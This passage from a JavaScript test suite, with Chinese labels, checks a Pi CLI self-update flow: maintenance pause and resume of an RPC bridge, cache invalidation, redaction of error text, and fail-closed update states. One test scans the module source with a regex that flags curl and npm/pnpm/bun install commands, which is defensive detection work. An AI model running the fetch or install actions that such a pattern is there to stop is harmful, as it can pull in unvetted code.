      events.some((e) => e.type === 'bridge_status' && e.state === 'maintenance' && e.phase === 'pausing') || JSON.stringify(events.slice(-2)));
    const settledPending = await pending;
    check('C2. 挂起请求被安全 settle（不会干等到超时）', () => settledPending === null || JSON.stringify(settledPending));
    check('C3. 当前 child 被要求退出（stdin.end + kill）', () => children[0].kills === 1 || children[0].kills);
    const paused = await pausedPromise;
    check('C4. pauseForMaintenance 等进程真的退出才 resolve', () =>
      (paused.ok === true && paused.stopped === true) || JSON.stringify(paused));
    check('C5. 退出后发 maintenance/stopped，且**没有**自动重启', () =>
      (events.some((e) => e.type === 'bridge_status' && e.state === 'maintenance' && e.phase === 'stopped') &&
        !events.some((e) => e.type === 'bridge_status' && e.state === 'starting' && events.indexOf(e) > 0)) ||
      JSON.stringify(events.filter((e) => e.type === 'bridge_status').map((e) => e.state + ':' + (e.phase || ''))));

    await sleep(30);
    check('C6. 维护期间不会拉起新 child（等一个 backoff 窗口也不动）', () => children.length === 1 || children.length);
    check('C7. 维护期间 send() 被拒绝（不再接受新命令）', () => {
      try {
        bridge.send({ type: 'prompt', message: 'hi' });
        return '居然发出去了';
      } catch (err) {
        return /更新|维护/.test(err.message) || err.message;
      }
    });
    const duringRequest = await bridge.request({ type: 'get_commands' }, { timeoutMs: 200 });
    check('C8. 维护期间 request() 直接回 null', () => duringRequest === null || JSON.stringify(duringRequest));
    const again = await bridge.pauseForMaintenance('pi-update');
    check('C9. 重复 pause → already-in-maintenance（防嵌套）', () =>
      (again.ok === false && again.code === 'already-in-maintenance') || JSON.stringify(again));
    check('C10. 维护态能从 getState() 读出来（刷新页面后前端才显示得对）', () =>
      Boolean(bridge.getState().maintenance && bridge.getState().maintenance.reason === 'pi-update') || JSON.stringify(bridge.getState().maintenance));

    const resumed = bridge.resumeFromMaintenance();
    check('C11. resume 之后正好启动一个新 child', () => (resumed.ok === true && children.length === 2) || JSON.stringify({ r: resumed, n: children.length }));
    check('C12. resume 只发一次 starting', () =>
      events.filter((e) => e.type === 'bridge_status' && e.state === 'starting').length === 2 ||
      events.filter((e) => e.type === 'bridge_status' && e.state === 'starting').length);
    check('C13. 再 resume → not-paused（不会顺手再拉起一个 pi）', () => {
      const r2 = bridge.resumeFromMaintenance();
      return (r2.ok === false && r2.code === 'not-paused' && children.length === 2) || JSON.stringify({ r2, n: children.length });
    });
    check('C14. resume 之后命令重新可用（child 活着）', () => {
      children[1].emit('spawn');
      bridge.send({ type: 'get_state' });
      return true;
    });
    /* 维护不应该污染崩溃退避：维护结束后再来一次「意外退出」，仍按正常崩溃路径重启 */
    const before = events.length;
    children[1].emit('exit', 1, null);
    await sleep(30);
    check('C15. 维护之后的意外退出仍走正常重启（crashStreak 没被维护搞脏）', () =>
      (children.length === 3 && events.slice(before).some((e) => e.state === 'exited')) ||
      JSON.stringify({ n: children.length, tail: events.slice(before).map((e) => e.state) }));
    runtime.setShuttingDown(true);
    bridge.stop();
  }

  /* ================= D. 身份 ================= */
  section('D. 身份：只解析一次、不 fallback');

  {
    const { update, state, entry } = harness({ afterUpgrade: '1.0.0' });
    await update.runUpdate(good());
    check('D1. 解析入口最多两次（一次给 canUpdate 显示、一次给更新），执行时用闸门那次', () =>
      state.resolved <= 2 || state.resolved);
    check('D2. runner 收到的是同一个 entry 对象（不是重新找的一份）', () =>
      state.runOpts[0].entry === entry || 'entry 不一致');
  }
  {
    const src = fs.readFileSync(path.join(__dirname, '..', 'server', 'pi-update.js'), 'utf8')
      .replace(/\/\*[\s\S]*?\*\//g, '')
      .replace(/^\s*\/\/.*$/gm, '');
    check('D3. 模块自己不起进程（没有 child_process / spawn / exec）', () =>
      !/child_process|spawn\(|execFile|execSync/.test(src) || '出现了进程启动代码');
    check('D4. 模块里没有别的安装方式（npm/pnpm/bun/curl/--all）', () =>
      !/(^|[^a-z])(npm|pnpm|bun|yarn)\s+(install|add|i)\b|curl\s|--all\b|--extensions\b|--models\b/.test(src) || '出现了别的安装路径');
  }
  {
    const serverSrc = fs.readFileSync(path.join(__dirname, '..', 'server.js'), 'utf8');
    check('D5. server 装配里 CLI 入口来自 launch identity（piLaunch.cliEntry()）', () => {
      /* P24 起「这份 Pi 的官方 CLI 入口」抽成了一个共享原语
       * （`resolvePiCliEntry()`）—— Pi 自更新与 Capability 安装共用它，
       * 免得两条路各解析一次、又各解析出不同的 pi。所以这里同时钉两件事：
       * 原语本身来自 launch identity，且 updater 接的就是它。 */
      const helper = /function resolvePiCliEntry\(\)[\s\S]{0,400}piLaunch\.cliEntry\(\)/.test(serverSrc);
      const wired = /resolveUpdaterTarget:\s*\(\)\s*=>\s*resolvePiCliEntry\(\)/.test(serverSrc);
      if (!helper) return '没有从 launch identity 派生 CLI 入口';
      return wired || 'updater 目标没有接到共享的 launch identity 原语上';
    });
    check('D6. 没有「PATH 再找一份 pi」的 fallback 分支（modify 里没有 bin="pi"）', () =>
      !/resolveUpdaterTarget[\s\S]{0,600}['"]pi['"]/.test(serverSrc) || '看起来有 fallback 到裸 pi 的路径');
  }

  {
    const { runPiSelfUpdate } = await import('../server/agents/cli.js');
    const { createPiLaunch } = await import('../server/pi-launch.js');
    const { npmShim } = require('./fixtures/pi-npm-shim.cjs');
    const root = fs.mkdtempSync(path.join(os.tmpdir(), 'pi-self-update-test-'));
    try {
      const npmPrefix = path.join(root, 'managed pi');
      const packageDir = path.join(npmPrefix, 'node_modules', ...PI_PACKAGE.split('/'));
      const file = path.join(packageDir, 'cli.cjs');
      fs.mkdirSync(packageDir, { recursive: true });
      fs.writeFileSync(file, `
        const fs = require('node:fs');
        const env = process.env;
        console.log(JSON.stringify({
          args: process.argv.slice(2), cwd: process.cwd(), files: fs.readdirSync('.'),
          prefixes: Object.keys(env).filter(key => key.toUpperCase() === 'NPM_CONFIG_PREFIX').map(key => env[key]),
          agent: env.PI_CODING_AGENT_DIR, proxy: env.HTTPS_PROXY,
          overrides: Object.keys(env).filter(key => /^(PI_SELF_UPDATE_COMMAND|PI_PACKAGE_DIR|PI_GUI_TOKEN)$/i.test(key)),
        }));
      `);
      const piBin = path.join(npmPrefix, 'pi.cmd');
      fs.writeFileSync(piBin, npmShim('cli.cjs'));
      fs.writeFileSync(path.join(packageDir, 'package.json'), JSON.stringify({ name: PI_PACKAGE, version: '1.0.0', bin: { pi: 'cli.cjs' } }));
      const entry = createPiLaunch({ piBin, isWin: true }).cliEntry();
      const env = Object.freeze({
        SystemRoot: process.env.SystemRoot, HTTPS_PROXY: 'http://localhost:1234',
        npm_config_prefix: path.join(root, 'user npm'), NPM_CONFIG_PREFIX: path.join(root, 'other'),
        PI_CODING_AGENT_DIR: root, PI_PACKAGE_DIR: root, PI_SELF_UPDATE_COMMAND: 'other', PI_GUI_TOKEN: 'fixture',
      });
      const args = ['update', '--self'];
      const result = await runPiSelfUpdate({ entry, args, env });
      assert.equal(result.ok, true);
      const observed = JSON.parse(result.stdout);
      check('D7. self-update 使用固定参数和唯一的已验证 npm prefix', () =>
        observed.args.join(' ') === 'update --self' && observed.prefixes.length === 1 && observed.prefixes[0] === fs.realpathSync.native(npmPrefix));
      check('D8. 自更新使用空目录和隔离的 Pi 设置，执行后清理', () =>
        observed.files.length === 0 && observed.agent === path.join(observed.cwd, 'agent') && !fs.existsSync(observed.cwd));
      check('D9. 自更新保留代理、移除命令和包覆盖，父进程配置不变', () =>
        observed.proxy === env.HTTPS_PROXY && !observed.overrides.length && env.npm_config_prefix === path.join(root, 'user npm'));
      const wrongTarget = await runPiSelfUpdate({ entry: { ...entry, npmPrefix: root }, args, env });
      const wrongArgs = await runPiSelfUpdate({ entry, args: [...args, '--all'], env });
      check('D10. 拒绝不匹配的前缀或额外参数', () => wrongTarget.spawnFailed && wrongArgs.spawnFailed);
      const direct = createPiLaunch({ piBin: file }).cliEntry();
      const standalone = await runPiSelfUpdate({ entry: direct, args, env: { SystemRoot: process.env.SystemRoot } });
      check('D11. 直接 JS 入口不会被当作 Windows npm 全局安装', () =>
        standalone.ok && JSON.parse(standalone.stdout).prefixes.length === 0);
    } finally {
      fs.rmSync(root, { recursive: true, force: true });
    }
  }

  /* ================= E. 缓存失效与版本复验 ================= */
  section('E. 缓存失效与版本复验');

  {
    const { update, state } = harness({ afterUpgrade: '1.0.0' });
    await update.runUpdate(good());
    const iInvalidate = state.sequence.indexOf('invalidate');
    const iForceRead = state.sequence.indexOf('read:force', iInvalidate + 1);
    check('E1. 成功路径：先清 identity-bound 缓存，再**强制**重读版本', () =>
      (state.invalidated === 1 && iInvalidate >= 0 && iForceRead > iInvalidate) || JSON.stringify(state.sequence));
    const afterCheck = await update.readStatus({});
    check('E2. 成功之后检查缓存作废（版本已经变了）', () => afterCheck.cached === false || '还命中旧缓存');
  }
  {
    const { update, state } = harness({ afterUpgrade: null });
    const r = await update.runUpdate(good());
    check('E3. updater 退出码 0 但版本没变 → verify-failed（不能说更新成功）', () =>
      (r.ok === false && r.code === 'verify-failed' && r.installedVersion === '0.99.2') || JSON.stringify(r));
    check('E4. 复验失败也必须恢复 bridge（否则永久停在维护态）', () => state.resumed === 1 || state.resumed);
    check('E5. 复验失败时 phase 是 failed', () => update.snapshot().phase === 'failed' || update.snapshot().phase);
  }
  {
    const { update, state } = harness({ runResult: { ok: false, exitCode: 1, stderr: 'npm ERR! code EACCES\n路径 C:\\Users\\someone\\.npmrc 不可写\nTOKEN=abc' } });
    const r = await update.runUpdate(good());
    check('E6. updater 非 0 → update-failed，且恢复 bridge', () =>
      (r.ok === false && r.code === 'update-failed' && state.resumed === 1) || JSON.stringify(r));
    check('E7. 错误文本脱敏（没有绝对路径、没有 token 原值）', () =>
      (!/[A-Za-z]:\\/.test(r.error) && !/TOKEN=abc/.test(r.error)) || r.error);
    check('E8. 只回一句话摘要，不回原始 stderr', () =>
      (typeof r.error === 'string' && r.error.length <= 240 && !/\n/.test(r.error)) || r.error);
  }
  {
    const { update, state } = harness({ runResult: { ok: false, timedOut: true } });
    const r = await update.runUpdate(good());
    check('E9. updater 超时 → update-timeout，且恢复 bridge', () =>
      (r.ok === false && r.code === 'update-timeout' && state.resumed === 1) || JSON.stringify(r));
  }
  {
    const { update, state } = harness({ runResult: new Error('spawn EPERM') });
    const r = await update.runUpdate(good());
    check('E10. runner 抛错 → update-spawn-failed / update-failed，且恢复 bridge', () =>
      (r.ok === false && state.resumed === 1 && ['update-spawn-failed', 'update-failed'].includes(r.code)) || JSON.stringify(r));
  }
  {
    const { update, state } = harness({ afterUpgrade: '1.0.0', verification: 'verified' });
    await update.runUpdate(good());
    const snap = update.snapshot();
    check('E11. 快照（诊断用）只含公开字段、不发请求', () => {
      const allowed = new Set(['phase', 'currentVersion', 'latestVersion', 'updateAvailable', 'verification', 'canUpdate', 'reason', 'running', 'cached', 'errorCode']);
      const extra = Object.keys(snap).filter((k) => !allowed.has(k));
      return (extra.length === 0 && snap.running === false) || JSON.stringify(extra);
    });
    check('E12. reset() 之后回到 idle（不残留上一次结论）', () => {
      update.reset();
      return update.snapshot().phase === 'idle' || update.snapshot().phase;
    });
  }

  /* ================= F. HTTP 层（handle） ================= */
  section('F. HTTP 层：方法 / 错误码 / 202 语义');

  {
    const { update } = harness({ afterUpgrade: '1.0.0' });
    const res = { code: 0, body: null };
    const fakeRes = {
      writeHead: (c) => {
        res.code = c;
        return fakeRes;
      },
      end: (b) => {
        res.body = b;
      },
    };
    const json = (r, code, body) => {
      r.writeHead(code);
      r.end(JSON.stringify(body));
    };
    await update.handle({ method: 'PUT', on: () => {}, headers: {} }, fakeRes, new URL('http://x/api/pi-update'), json);
    check('F1. 非 GET/POST → 405 JSON', () => (res.code === 405 && /method-not-allowed/.test(res.body)) || JSON.stringify(res));

    const req = new EventEmitter();
    req.method = 'POST';
    req.headers = {};
    const p = update.handle(req, fakeRes, new URL('http://x/api/pi-update'), json);
    await tick();
    req.emit('data', Buffer.from('{ not json'));
    req.emit('end');
    await p;
    check('F2. 请求体不是 JSON → 400 bad-body', () => (res.code === 400 && /bad-body/.test(res.body)) || JSON.stringify(res));

    const req2 = new EventEmitter();
    req2.method = 'POST';
    req2.headers = {};
    const p2 = update.handle(req2, fakeRes, new URL('http://x/api/pi-update'), json);
    await tick();
    req2.emit('data', Buffer.from(JSON.stringify(good())));
    req2.emit('end');
    await p2;
    check('F3. 合法 POST → 202 accepted + phase=updating（前端据此开始轮询）', () =>
      (res.code === 202 && /"accepted":true/.test(res.body) && /"phase":"updating"/.test(res.body)) || JSON.stringify({ code: res.code, body: res.body }));
    await sleep(20);
    check('F4. 后台跑完后快照变成 latest', () => update.snapshot().phase === 'latest' || update.snapshot().phase);
  }
  {
    const { update } = harness({ env: { PI_OFFLINE: '1' } });
    const res = { code: 0, body: null };
    const json = (r, code, body) => {
      res.code = code;
      res.body = JSON.stringify(body);
    };
    await update.handle({ method: 'GET', headers: {} }, {}, new URL('http://x/api/pi-update'), json);
    check('F5. GET 离线 → 200 + ok:false/offline（业务结果不用 5xx）', () =>
      (res.code === 200 && /"errorCode":"offline"/.test(res.body)) || JSON.stringify(res));
  }

  /* ================= G. 更新期间 / 终态的 GET 语义（blocker 1） =================
   *
   * 这一组就是这次要修的三个真实缺陷里的第一个：
   * 「更新中 GET 回旧 TTL cache（phase=available / running=false）」会让前端
   * 停掉轮询并重新点亮「更新到 1.0.0」按钮；「失败终态被下一次检查覆盖」
   * 则会把真正的失败原因抹掉。 */
  section('G. 更新状态与检查缓存必须分开（GET 语义）');

  {
    /* 让 updater 卡住：在 updating 相位采样 GET */
    let releaseGate;
    const gate = new Promise((r) => {
      releaseGate = r;
    });
    const { update, state } = harness({ afterUpgrade: '1.0.0', runGate: gate });
    const before = await update.readStatus({});
    check('G1. 前置：更新前检查给出 available（这才是可以点的状态）', () =>
      (before.phase === 'available' && before.updateAvailable === true) || JSON.stringify(before));
    const fetchCallsBefore = state.calls.length;

    const started = await update.startUpdate({
      action: 'update', confirm: true, expectedCurrentVersion: '0.99.2', expectedLatestVersion: '1.0.0',
    });
    check('G2. POST 被接受（202 语义：accepted + phase=updating）', () =>
      (started.ok === true && started.accepted === true && started.phase === 'updating') || JSON.stringify(started));

    const during = await update.readStatus({});
    check('G3. **更新中 GET 不能回旧缓存**：phase=updating / running=true / canUpdate=false', () =>
      (during.phase === 'updating' && during.running === true && during.canUpdate === false && during.updateAvailable === true) ||
      JSON.stringify(during));
    check('G4. 更新中 GET 不打公网（不重新检查）', () =>
      state.calls.length === fetchCallsBefore || `${fetchCallsBefore} → ${state.calls.length}`);
    check('G5. 更新中 GET 保留本次 update 的 context（当前 0.99.2 → 目标 1.0.0）', () =>
      (during.currentVersion === '0.99.2' && during.latestVersion === '1.0.0') || JSON.stringify(during));

    releaseGate();
    /* 等后台更新跑完 */
    for (let i = 0; i < 100 && update.isRunning(); i++) await new Promise((r) => setTimeout(r, 5));
    const after = await update.readStatus({});
    check('G6. 更新成功后 GET：phase=latest / running=false / installedVersion 是新版本', () =>
      (after.phase === 'latest' && after.running === false && after.installedVersion === '1.0.0' && after.currentVersion === '1.0.0') ||
      JSON.stringify(after));
    check('G7. 成功后 updateAvailable=false（不能再显示「更新到 x」）', () =>
      after.updateAvailable === false || JSON.stringify(after));
    const fetchCallsAfterSuccess = state.calls.length;
    const again = await update.readStatus({});
    check('G8. 成功终态不会被下一次普通 GET 用新检查覆盖', () =>
      (again.phase === 'latest' && state.calls.length === fetchCallsAfterSuccess) || JSON.stringify({ again, calls: state.calls.length }));
    const forced = await update.readStatus({ force: true });
    check('G9. 用户显式 force 检查才允许覆盖终态（并真的打一次公网）', () =>
      (state.calls.length === fetchCallsAfterSuccess + 1 && forced.phase === 'latest') ||
      JSON.stringify({ calls: state.calls.length, forced }));
    check('G10. 相位序列属实：verifying / restarting 都出现过', () =>
      (state.phaseAt.invalidate === 'verifying' && state.phaseAt.resume === 'restarting') || JSON.stringify(state.phaseAt));
  }

  {
    /* 失败终态：绝不能被轮询里的新检查覆盖成 available */
    const { update, state } = harness({
      runResult: { ok: false, exitCode: 1, stderr: 'npm ERR! code EACCES\nC:\\Users\\someone\\.npmrc' },
    });
    await update.readStatus({});
    const r = await update.runUpdate({
      action: 'update', confirm: true, expectedCurrentVersion: '0.99.2', expectedLatestVersion: '1.0.0',
    });
    check('G11. updater 失败 → 结果 ok:false / code=update-failed', () =>
      (r.ok === false && r.code === 'update-failed') || JSON.stringify(r));
    const callsAfterFail = state.calls.length;
    const g1 = await update.readStatus({});
    check('G12. 失败后 GET：phase=failed / running=false / 带 errorCode 与脱敏 error', () =>
      (g1.phase === 'failed' && g1.running === false && g1.errorCode === 'update-failed' &&
        typeof g1.error === 'string' && !/[A-Za-z]:\\/.test(g1.error)) || JSON.stringify(g1));
    check('G13. 失败后 GET 不打公网（不会被新检查覆盖成 available）', () =>
      (state.calls.length === callsAfterFail && g1.updateAvailable === false) ||
      JSON.stringify({ calls: state.calls.length, was: callsAfterFail, g1 }));
    const g2 = await update.readStatus({});
    check('G14. 连续轮询都还是 failed（不是「一次之后又变回 available」）', () =>
      (g2.phase === 'failed' && g2.errorCode === 'update-failed' && state.calls.length === callsAfterFail) || JSON.stringify(g2));
    check('G15. 失败终态仍带版本信息（有证据时给出 current/latest）', () =>
      (g1.currentVersion === '0.99.2' && g1.latestVersion === '1.0.0') || JSON.stringify(g1));
    const forced = await update.readStatus({ force: true });
    check('G16. force 检查允许离开失败终态（用户主动要新检查）', () =>
      (forced.phase === 'available' && forced.updateAvailable === true && state.calls.length === callsAfterFail + 1) ||
      JSON.stringify({ forced, calls: state.calls.length }));
  }

  {
    /* 诊断快照也不许在更新中/终态时说「可以更新」 */
    const { update } = harness({ afterUpgrade: '1.0.0' });
    await update.readStatus({});
    await update.runUpdate({ action: 'update', confirm: true, expectedCurrentVersion: '0.99.2', expectedLatestVersion: '1.0.0' });
    const snap = update.snapshot();
    check('G17. 终态下诊断快照同样反映 latest（不是缓存的 available）', () =>
      (snap.phase === 'latest' && snap.updateAvailable === false && snap.running === false) || JSON.stringify(snap));
  }

  {
    const children = [], launches = [];
    const runtime = createRuntime({ initialCwd: process.cwd() });
    const bridge = createRpcBridge({ runtime, publish: () => {}, piBin: 'fixture-pi', isWin: false,
      env: { PI_NO_CONTINUE: '1' }, spawnProcess: (command, args) => {
        launches.push([command, ...args]); const child = fakeChild(); children.push(child); return child;
      }, killProcessTree: child => child.kill() });
    bridge.start(); children[0].emit('spawn');
    const paused = await bridge.pauseForMaintenance('message-edit-recovery');
    check('C-recovery1. 旧执行通道确实退出后才提供隔离证明', paused.ok === true);
    const sessionPath = path.resolve('fixture-session.jsonl');
    bridge.resumeFromMaintenance({ sessionPath }); await tick();
    const args = launches[1] || [];
    check('C-recovery2. 恢复精确 native 文件而非 --continue 或新会话',
      args[args.indexOf('--session') + 1] === sessionPath && !args.includes('--continue'));
    runtime.setShuttingDown(true); bridge.stop();
  }

  /* ================= H. maintenance 超时（blocker 2） ================= */
  section('H. pauseForMaintenance：超时不算「已停止」');

  {
    const neverExit = () => {
      const child = fakeChild();
      child.kill = () => {
        child.kills++;
        /* **故意不 emit exit**：模拟 taskkill 没杀干净 / 包装进程还在 */
      };
      return child;
    };
    const children = [];
    const events = [];
    const runtime = createRuntime({ initialCwd: process.cwd() });
    const bridge = createRpcBridge({
      runtime,
      publish: (e) => events.push(e),
      piBin: 'fake-pi',
      isWin: true,
      env: {},
      spawnProcess: () => {
        const c = neverExit();
        children.push(c);
        return c;
      },
      killProcessTree: (c) => c.kill(),
      pauseTimeoutMs: 60,
      restartDelayMs: 0,
    });
    bridge.start();
    children[0].emit('spawn');
    const paused = await bridge.pauseForMaintenance('pi-update');
    check('H1. 进程没退出 → pause 失败（不是 ok:true/stopped:true）', () =>
      (paused.ok === false && paused.code === 'pause-timeout') || JSON.stringify(paused));
    check('H2. 超时后维护态被撤销（进程还活着，bridge 继续可用）', () =>
      bridge.getState().maintenance === null || JSON.stringify(bridge.getState().maintenance));
    check('H3. 超时后关闭的命令通道如实显示 error，不凭 PID 猜 ready', () =>
      bridge.getState().bridgeState === 'error' && !events.some((e) => e.type === 'bridge_status' && e.state === 'ready') ||
      JSON.stringify(events.filter((e) => e.type === 'bridge_status').map((e) => e.state)));
    check('H4. 超时不会产生第二个 Pi child', () => children.length === 1 || children.length);
    check('H5. 超时后 bridge 不卡维护：命令被干净拒绝，不会写到已关闭的 stdin', () => {
      try {
        bridge.send({ type: 'get_state' });
        return true;
      } catch (err) {
        return /子进程未运行|维护|重启/.test(err.message) || err.message;
      }
    });
    const againPause = await bridge.pauseForMaintenance('pi-update');
    check('H6. 超时后可以再试一次 pause（状态没卡死，仍然给出确定结论）', () =>
      (againPause.ok === false && againPause.code === 'pause-timeout') || JSON.stringify(againPause));
    /* 迟到的退出仍然按正常崩溃路径收口：重启一次，且不再有维护残留 */
    children[0].emit('exit', 1, null);
    await sleep(40);
    check('H7. 迟到的退出仍走正常重启（crash backoff 没被维护搞脏）', () =>
      (children.length === 2 && bridge.getState().maintenance === null) || JSON.stringify({ n: children.length, m: bridge.getState().maintenance }));
    runtime.setShuttingDown(true);
    bridge.stop();
  }

  {
    /* updater 侧：pause 超时必须让它一次都不跑 */
    const { update, state } = harness({ pause: { ok: false, code: 'pause-timeout' } });
    await update.readStatus({});
    const r = await update.runUpdate({ action: 'update', confirm: true, expectedCurrentVersion: '0.99.2', expectedLatestVersion: '1.0.0' });
    check('H8. pause 超时 → updater 调用次数为 0，结果码是 pause-timeout', () =>
      (state.runArgs.length === 0 && r.ok === false && r.code === 'pause-timeout') || JSON.stringify({ calls: state.runArgs.length, r }));
    check('H9. pause 超时的提示说清「不会在它还活着时替换运行时」', () =>
      /没有退出|还活着/.test(r.error) || r.error);
    check('H10. pause 超时不 resume（不是我们停的），也不碰缓存失效', () =>
      (state.resumed === 0 && state.invalidated === 0) || JSON.stringify(state));
  }

  /* ================= I. 主会话活动与更新闸门（blocker 3） ================= */
  section('I. 活动生命周期（agent_start → agent_settled）与闸门');

  {
    const { createPiActivity } = await import('../server/pi-activity.js');
    const act = createPiActivity();
    act.noteCommandAccepted({ type: 'prompt' });
    check('I1. prompt 已被桥接受、agent_start 还没到 → 仍算忙（竞态窗口）', () =>
      Boolean(act.busy()) || JSON.stringify(act.state()));
    act.observe({ type: 'agent_start' });
    check('I2. agent_start → 忙', () => Boolean(act.busy()) || JSON.stringify(act.state()));
    act.observe({ type: 'agent_end', willRetry: true });
    check('I3. agent_end(willRetry=true) **不算结束**：仍忙（自动重试还没跑）', () =>
      Boolean(act.busy()) || JSON.stringify(act.state()));
    act.observe({ type: 'agent_start' });
    act.observe({ type: 'agent_end', willRetry: false });
    check('I4. 第二轮 run 的 agent_end（即使不重试）也仍算忙 —— 只有 settled 才算完', () =>
      Boolean(act.busy()) || JSON.stringify(act.state()));
    act.observe({ type: 'agent_settled' });
    check('I5. agent_settled → 空闲（这时才允许更新）', () => act.busy() === null || JSON.stringify(act.state()));
  }
  {
    const { createPiActivity } = await import('../server/pi-activity.js');
    const act = createPiActivity();
    act.noteCommandAccepted({ type: 'prompt' });
    act.observe({ type: 'response', command: 'prompt', success: true, data: { disposition: 'handled' } });
    check('I6. prompt 应答 disposition=handled（不会开 run）→ 撤回 pending', () =>
      act.busy() === null || JSON.stringify(act.state()));
    const act2 = createPiActivity();
    act2.noteCommandAccepted({ type: 'prompt' });
    act2.observe({ type: 'response', command: 'prompt', success: true, data: { disposition: 'queued' } });
    check('I7. disposition=queued（排队等着跑）→ 仍然忙', () => Boolean(act2.busy()) || JSON.stringify(act2.state()));
    const act3 = createPiActivity();
    act3.noteCommandAccepted({ type: 'prompt' });
    act3.observe({ type: 'response', command: 'prompt', success: true, data: { disposition: 'started' } });
    check('I8. disposition=started → 仍然忙（等 agent_settled）', () => Boolean(act3.busy()) || JSON.stringify(act3.state()));
  }
  {
    const { createPiActivity } = await import('../server/pi-activity.js');
    for (const state of ['starting', 'restarting', 'exited', 'error', 'no-project', 'maintenance']) {
      const act = createPiActivity();
      act.observe({ type: 'agent_start' });
      act.observe({ type: 'bridge_status', state });
      check(`I9. bridge ${state} → 确定收口（不允许 busy 永久挂住）`, () =>
        act.busy() === null || JSON.stringify(act.state()));
    }
    const act = createPiActivity();
    act.observe({ type: 'agent_start' });
    act.noteCommandAccepted({ type: 'new_session' });
    check('I10. new_session → 换时间线，清账', () => act.busy() === null || JSON.stringify(act.state()));
  }
  {
    /* 闸门与真实 activity 串起来：activity 说忙 → prepare 就拒绝，一次 updater 都不跑 */
    const { createPiActivity } = await import('../server/pi-activity.js');
    const act = createPiActivity();
    const { update, state } = harness({ busy: () => act.busy(), afterUpgrade: '1.0.0' });
    await update.readStatus({});
    act.noteCommandAccepted({ type: 'prompt' });
    const r = await update.runUpdate({ action: 'update', confirm: true, expectedCurrentVersion: '0.99.2', expectedLatestVersion: '1.0.0' });
    check('I11. prompt 已提交但 agent_start 未到 → 更新被拒（busy-turn），updater 一次没跑', () =>
      (r.ok === false && r.code === 'busy-turn' && state.runArgs.length === 0 && state.paused === 0) ||
      JSON.stringify({ r, calls: state.runArgs.length }));
    act.observe({ type: 'agent_start' });
    act.observe({ type: 'agent_end', willRetry: true });
    const r2 = await update.runUpdate({ action: 'update', confirm: true, expectedCurrentVersion: '0.99.2', expectedLatestVersion: '1.0.0' });
    check('I12. agent_end(willRetry=true) 之后更新仍被拒（自动重试还没跑完）', () =>
      (r2.ok === false && r2.code === 'busy-turn' && state.runArgs.length === 0) || JSON.stringify(r2));
    act.observe({ type: 'agent_settled' });
    const r3 = await update.runUpdate({ action: 'update', confirm: true, expectedCurrentVersion: '0.99.2', expectedLatestVersion: '1.0.0' });
    check('I13. agent_settled 之后才放行（真的走到 updater）', () =>
      (r3.ok === true && state.runArgs.length === 1) || JSON.stringify({ r3, calls: state.runArgs.length }));
  }

  /* ================= J. 暂停失败也必须落 failed 终态 =================
   *
   * 真实缺陷的形态：`execute()` 在暂停失败时**提前 return**，绕过了终态写入，
   * 于是留下 `updateState != null && updateInflight == null && result == null`。
   * `updateStatusPayload()` 读不出「失败」，就报 `phase:'latest'` ——
   * updater 一次都没跑，界面却说「已是最新版本」。这是**假成功**，比报错危险。
   * 这一组把每条暂停失败路径的终态都钉住。 */
  section('J. 暂停失败 → failed 终态（不能报 latest）');

  const waitDone = async (update) => {
    for (let i = 0; i < 100 && update.isRunning(); i++) await sleep(5);
  };
  const updateBody = { action: 'update', confirm: true, expectedCurrentVersion: '0.99.2', expectedLatestVersion: '1.0.0' };

  /* 三条暂停失败路径共用一套断言（只换 code 与期望的 errorCode）。 */
  const pauseFailureCases = [
    { pauseCode: 'pause-timeout', expect: 'pause-timeout' },
    { pauseCode: 'pause-failed', expect: 'pause-failed' },
    { pauseCode: 'already-in-maintenance', expect: 'update-running' },
  ];
  for (const c of pauseFailureCases) {
    const { update, state } = harness({ pause: { ok: false, code: c.pauseCode } });
    const before = await update.readStatus({});
    check(`J.${c.pauseCode} 前置：更新前是 available`, () =>
      (before.phase === 'available' && before.updateAvailable === true) || JSON.stringify(before));
    const started = await update.startUpdate(updateBody);
    check(`J.${c.pauseCode} POST 被接受（accepted + phase=updating）`, () =>
      (started.ok === true && started.accepted === true && started.phase === 'updating') || JSON.stringify(started));
    await waitDone(update);
    const after = await update.readStatus({ force: false });
    check(`J.${c.pauseCode} **GET 是 failed，不是 latest**（ok:false / running:false）`, () =>
      (after.ok === false && after.phase === 'failed' && after.running === false) || JSON.stringify(after));
    check(`J.${c.pauseCode} errorCode=${c.expect} + 脱敏 error`, () =>
      (after.errorCode === c.expect && typeof after.error === 'string' && after.error.length > 0 &&
        !/[A-Za-z]:\\/.test(after.error)) || JSON.stringify(after));
    check(`J.${c.pauseCode} 保留版本上下文（0.99.2 → 1.0.0）`, () =>
      (after.currentVersion === '0.99.2' && after.latestVersion === '1.0.0') || JSON.stringify(after));
    check(`J.${c.pauseCode} updateAvailable=false（不再显示「更新到 x」）`, () =>
      (after.updateAvailable === false && after.canUpdate === false) || JSON.stringify(after));
    check(`J.${c.pauseCode} updater 一次都没跑`, () =>
      (state.paused === 1 && state.runArgs.length === 0) || JSON.stringify({ paused: state.paused, runs: state.runArgs.length }));
    check(`J.${c.pauseCode} 没暂停成功就**不 resume**（维护态不是我们的）`, () =>
      state.resumed === 0 || state.resumed);
    check(`J.${c.pauseCode} 不 invalidateCaches（一个字节都没改）`, () =>
      state.invalidated === 0 || state.invalidated);
    const st = update._internals.state();
    check(`J.${c.pauseCode} 不变量：终态存在就一定有 result`, () =>
      (!st.running && st.hasUpdateState ? st.hasResult : true) || JSON.stringify(st));
    const again = await update.readStatus({ force: false });
    check(`J.${c.pauseCode} 连续 GET 保持 failed（不会被新检查覆盖）`, () =>
      (again.phase === 'failed' && again.errorCode === c.expect) || JSON.stringify(again));
    const snap = update.snapshot();
    check(`J.${c.pauseCode} 诊断快照同样是 failed`, () =>
      (snap.phase === 'failed' && snap.running === false && snap.errorCode === c.expect) || JSON.stringify(snap));
    const forced = await update.readStatus({ force: true });
    check(`J.${c.pauseCode} force 检查才允许离开终态`, () =>
      (forced.phase === 'available' && forced.updateAvailable === true) || JSON.stringify(forced));
  }

  {
    /* 不变量本身：终态 + 没有 result（自相矛盾）必须 **fail closed**。
     * 正常路径现在产生不出这个状态（出口只有一个 finishUpdate），
     * 所以直接喂给那个纯函数，钉住「绝不报 latest」。 */
    const { update } = harness();
    const inconsistent = update._internals.updateStatusPayload({
      phase: 'failed',
      ctx: { currentVersion: '0.99.2', latestVersion: '1.0.0', verification: 'unverified' },
      result: null,
    });
    check('J11. 自相矛盾的终态（result=null）fail closed：不报 latest', () =>
      (inconsistent.phase === 'failed' && inconsistent.ok === false &&
